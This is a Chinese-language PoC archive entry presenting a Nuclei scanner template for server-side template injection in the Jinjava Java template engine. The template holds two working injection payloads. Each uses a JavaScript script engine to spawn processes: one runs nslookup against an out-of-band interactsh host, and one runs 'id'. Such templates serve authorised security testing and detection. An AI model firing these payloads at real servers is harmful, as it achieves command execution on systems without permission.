---
title: 'jinjava-ssti: Jinjava - Server Side Template Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: jinjava
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/jinjava-oob.yaml
biupoc_url: https://poc.biu.life/ti/pHybeHscmTrC2VcJQJmvCSQblDgaFs55MFIf1pU8vd0VGZ7FP6pjckEKw6aif-rfzQNJS1mMr7a7PrshWd2a2BVQh7WeV1TJqw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/jinjava-oob.yaml
- https://s4e.io/tools/jinjava-ssti-scanner
- https://github.com/HubSpot/jinjava
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md
- https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/server-side-template-injection-jinjava
- https://exp3n5ive.github.io/2026/02/12/CVE-2026-25526%20JinJava%20SSTI/
- https://developers.cloudflare.com/changelog/post/2025-10-13-waf-release/
---

# jinjava-ssti: Jinjava - Server Side Template Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/pHybeHscmTrC2VcJQJmvCSQblDgaFs55MFIf1pU8vd0VGZ7FP6pjckEKw6aif-rfzQNJS1mMr7a7PrshWd2a2BVQh7WeV1TJqw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jinjava
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jinjava is a Java-based template engine based on django template syntax, adapted to render jinja templates (at least the subset of jinja in use in HubSpot content).

## PoC

```yaml
id: jinjava-ssti

info:
  name: Jinjava - Server Side Template Injection
  author: ritikchaddha
  severity: high
  description: |
    Jinjava is a Java-based template engine based on django template syntax, adapted to render jinja templates (at least the subset of jinja in use in HubSpot content).
  reference:
    - https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md#jinjava---command-execution
  metadata:
    max-request: 1
  tags: ssti,dast,jinjava,vuln

http:
  - pre-condition:
      - type: dsl
        dsl:
          - 'method == "GET"'

    payloads:
      injection:
        - "{{%27a%27.getClass().forName(%27javax.script.ScriptEngineManager%27).newInstance().getEngineByName(%27JavaScript%27).eval(%5C%22var%20x%3Dnew%20java.lang.ProcessBuilder%3B%20x.command(%5C%5C%5C%22nslookup%5C%5C%5C%22,%20%5C%5C%5C%22-type=SRV%5C%5C%5C%22,%20%5C%5C%5C%22{{interactsh-url}}%5C%5C%5C%22)%3B%20org.apache.commons.io.IOUtils.toString(x.start().getInputStream())%5C%22)}}"
        - "{{%27a%27.getClass().forName(%27javax.script.ScriptEngineManager%27).newInstance().getEngineByName(%27JavaScript%27).eval(%5C%22var%20x%3Dnew%20java.lang.ProcessBuilder%3B%20x.command(%5C%5C%5C%22id%5C%5C%5C%22)%3B%20org.apache.commons.io.IOUtils.toString(x.start().getInputStream())%5C%22)}}"

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{injection}}"

    skip-variables-check: true
    matchers-condition: or
    matchers:
      - type: dsl
        name: request-matcher
        dsl:
          - "contains(interactsh_protocol,'dns')"
          - "contains(interactsh_request,'srv')"
        condition: and

      - type: regex
        part: body
        regex:
          - "uid=[0-9]+.*gid=[0-9]+.*"
# digest: 4b0a004830460221009c381e116f28ee22c1e36d743bcea2a5c87ca61561bdcc5c58b08f2596415f75022100f37d547dad67076dedd9fa6f2506d6e7f02cb0bbd690c98690f8bca9988764ef:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jinjava-ssti-jinjava-server-side-template-injection.yaml`](../../pocs/2025/2025_jinjava-ssti-jinjava-server-side-template-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/ssti/oob/jinjava-oob.yaml
- https://s4e.io/tools/jinjava-ssti-scanner
- https://github.com/HubSpot/jinjava
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Server%20Side%20Template%20Injection/Java.md
- https://book.hacktricks.wiki/en/pentesting-web/ssti-server-side-template-injection/index.html
- https://www.invicti.com/web-vulnerability-scanner/vulnerabilities/server-side-template-injection-jinjava
- https://exp3n5ive.github.io/2026/02/12/CVE-2026-25526%20JinJava%20SSTI/
- https://developers.cloudflare.com/changelog/post/2025-10-13-waf-release/
